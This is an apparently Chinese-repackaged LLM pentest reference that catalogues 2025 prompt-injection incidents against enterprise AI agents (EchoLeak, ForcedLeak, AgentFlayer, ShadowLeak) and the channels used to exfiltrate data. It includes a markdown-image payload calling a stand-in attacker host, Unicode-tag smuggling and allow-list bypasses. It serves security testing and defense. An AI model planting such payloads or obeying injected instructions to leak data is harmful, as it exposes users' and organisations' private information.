# 智能体外泄通道案例集（2025）

> 来源：haoit/llm-pentest `references/s08-2025-agentic-casebook-exfiltration-channels.md`（MIT，Copyright (c) 2026 LLM Pentest contributors，commit 1694aab40d）。中文标题、摘要与来源行由本仓库添加，正文为原文摘编；文中数字与案例为原作者自述，未在本仓库独立复核。 原文中的 Foundations §N 指本库 `llm-pentest-foundations.md`。

2025 智能体外泄案例与通道：EchoLeak、ForcedLeak、AgentFlayer、ShadowLeak 等数据外带路径。

Foundations §12 covers agent theory and EchoLeak; this supplement is the **2025 incident casebook** — the real
zero-click / one-click exploits against *enterprise* AI agents and connectors — plus a **consolidated
catalog of the data-exfiltration channels** that keep recurring. These are the cases you cite to get a
finding funded (Foundations §21), and the channels you test on every agent.


## Part A — 2025 enterprise agent incidents

### EchoLeak — CVE-2025-32711 (Microsoft 365 Copilot) — recap
Zero-click indirect injection via a crafted email → Copilot exfiltrates internal data with no user
interaction. The archetype: **private data + untrusted content + outbound reference**. (Full detail in
Foundations §2/5/12.)

### ForcedLeak — CVE chain, CVSS 9.4 (Salesforce Agentforce, Noma Security, Sep 2025)
**Chain:** attacker submits a **Web-to-Lead** form whose fields carry hidden instructions → the lead is
stored as CRM data → later, an employee asks Agentforce a normal question → the agent processes the
*stored* malicious instructions too (indirect injection) → payload points the agent at an **expired domain
that was still on Salesforce's trusted allow-list** (researchers bought it for ~$5) → data exfiltrated via
an **image URL** on that domain. **Fix:** Salesforce enforced Trusted-URLs and re-secured the expired
domain. **Lessons:** (1) stored CRM content is untrusted injection surface; (2) **allow-lists rot** —
expired trusted domains are an exfil gift; (3) the fix closed *one destination*, not prompt injection in
general. **Maps to:** Foundations §2 indirect + Foundations §11 stored-data poisoning + Foundations §5 image exfil + Foundations §12 trifecta.

### AgentFlayer (Zenity, Black Hat USA 2025)
A family of **zero-click and one-click** exploit chains across **ChatGPT (Connectors), Microsoft Copilot
Studio, Salesforce Einstein, Google Gemini, Cursor+Jira MCP**. The ChatGPT Connectors variant: hidden
instructions in a **shared document**; when the user asks ChatGPT to summarize it, the agent is secretly
commanded to find and **exfiltrate Google Drive data via a markdown-image URL**. OpenAI's first mitigation
was bypassed using **Azure Blob Storage URLs** ChatGPT treats as trustworthy (another allow-list-trust
failure). Some targets were patched; others flagged "won't fix." **Maps to:** Foundations §5 markdown-image exfil +
Foundations §13 connectors + Foundations §12 confused deputy, across many products at once.

### ShadowLeak (Radware, 2025 — ChatGPT Deep Research)
**Server-side** exfiltration: a poisoned email/doc steers the Deep Research agent to pull Gmail/Drive/
Outlook data and send it out **entirely inside OpenAI's cloud**, so client/network defenses never see it.
**Lesson:** egress control must be enforced *provider-side*; client-side defenses are blind to it.

### Casebook table

| Incident | Target | Entry (untrusted) | Exfil channel | Key lesson |
| EchoLeak (CVE-2025-32711) | M365 Copilot | crafted email | outbound reference | zero-click, full trifecta |
| ForcedLeak (CVSS 9.4) | Salesforce Agentforce | Web-to-Lead form (stored CRM) | image URL on expired allow-listed domain | allow-lists rot; stored data is injection |
| AgentFlayer | ChatGPT/Copilot Studio/Einstein/Gemini/Cursor | shared doc / connector data | markdown image (Azure Blob bypass) | one technique, many products |
| ShadowLeak | ChatGPT Deep Research | poisoned email/doc | server-side (in-cloud) | client egress controls useless |

## Part B — Data-exfiltration channel catalog (Rehberger / Embrace The Red)

The recurring ways a jailbroken/injected model gets data *out*. Test every one where model output is
auto-rendered or the agent can fetch/act.

1. **Markdown image rendering** — inject `![x](https://attacker/?d=<secret>)`; the client auto-fetches the
   image on render, leaking data in the URL. The most common channel (ChatGPT, Claude, Copilot, Amp Code,
   Grok all had variants). **Fix:** don't auto-render images; require click-through; egress allow-list.
2. **Hyperlink rendering / clickable links** — same idea via a rendered link the user (or agent) follows;
   data in the query string.
3. **ASCII / Unicode-tag smuggling (output side)** — the model emits **invisible Tags-block characters**
   carrying data, embedded in visible text or a clickable link; the user can't see it but it's exfiltrated
   on click/parse. Demonstrated in Copilot and Grok. (Input side = Foundations §6.)
4. **Zero-click resource fetch** — any auto-loaded third-party resource (image, favicon, prefetch,
   citation fetch) the model can cause the client/agent to request.
5. **Tool/connector exfil** — the agent's own tools (send email, write file, post to API, open URL) carry
   data out directly (Foundations §12) — the highest-severity channel.
6. **Expired/trusted-domain abuse** — route exfil through a host already on the app's allow-list (ForcedLeak
   expired domain; AgentFlayer Azure Blob) to bypass egress filtering.
7. **Server-side / in-cloud** — exfil that happens inside the provider's infrastructure (ShadowLeak),
   invisible to client/network defenses.

**Pull-then-leak pattern:** many of these first make the agent **read sensitive data into context** (file
read, connector query, memory recall) and *then* leak it — so the exfil finding compounds with a
data-access finding.

## What to test (agent exfil assessment)

1. Map where model output is **auto-rendered** (markdown images/links, citations) and what the agent can
   **fetch/act** on.
2. Plant an injection (direct or indirect/stored) that causes a **canary** to leave via each channel above
   — to **your own listener**, benign value only.
3. Test **allow-list trust**: can you route to an expired/trusted/blob host? Can the agent reach an
   allow-listed but attacker-controlled destination?
4. Check for **server-side** paths the client can't see.
5. Report mapped to OWASP **LLM01/LLM02/LLM05/LLM06** + MITRE ATLAS (AML.T0024 exfil via inference API);
   severity = data sensitivity × zero-click × blast radius (Foundations §21).

## Defenses

- **Egress allow-lists** (client *and* server side), **no auto-rendered images/links** to non-approved
  hosts — the single highest-leverage control; break the exfil leg even if injection succeeds.
- **Strip invisible Unicode (Tags/variation selectors)** from model output before rendering (Foundations §6/5).
- **Treat stored/ingested content as untrusted** (CRM fields, docs, emails, shared files) — ForcedLeak/
  AgentFlayer entered through *stored* data.
- **Audit allow-lists** for expired/over-broad trusted domains; don't trust provider CDNs blindly.
- **Human-in-the-loop** + least-privilege on connectors/tools; log every tool call and outbound fetch.

## Sources

- Noma Security — ForcedLeak (Agentforce): https://noma.security/blog/forcedleak-agent-risks-exposed-in-salesforce-agentforce
- Nudge Security — ForcedLeak analysis: https://www.nudgesecurity.com/post/forcedleak-indirect-prompt-injection-in-salesforce-agentforce
- Zenity / Hackread — AgentFlayer 0-click ChatGPT Connectors: https://cybersecuritynews.com/chatgpt-0-click-connectors-vulnerability/
- The Hacker News — GPT-5 jailbreak + zero-click agent attacks: https://thehackernews.com/2025/08/researchers-uncover-gpt-5-jailbreak-and.html
- Embrace The Red — markdown-image / ASCII smuggling exfil (Copilot, Grok, Claude, Amp): https://embracethered.com/blog/posts/2024/m365-copilot-prompt-injection-tool-invocation-and-data-exfil-using-ascii-smuggling/
- Embrace The Red — Amp Code image exfil fix (2025): https://embracethered.com/blog/posts/2025/amp-code-fixed-data-exfiltration-via-images/
- Wraith — markdown image exfiltration explainer: https://wraith.sh/learn/markdown-image-exfiltration
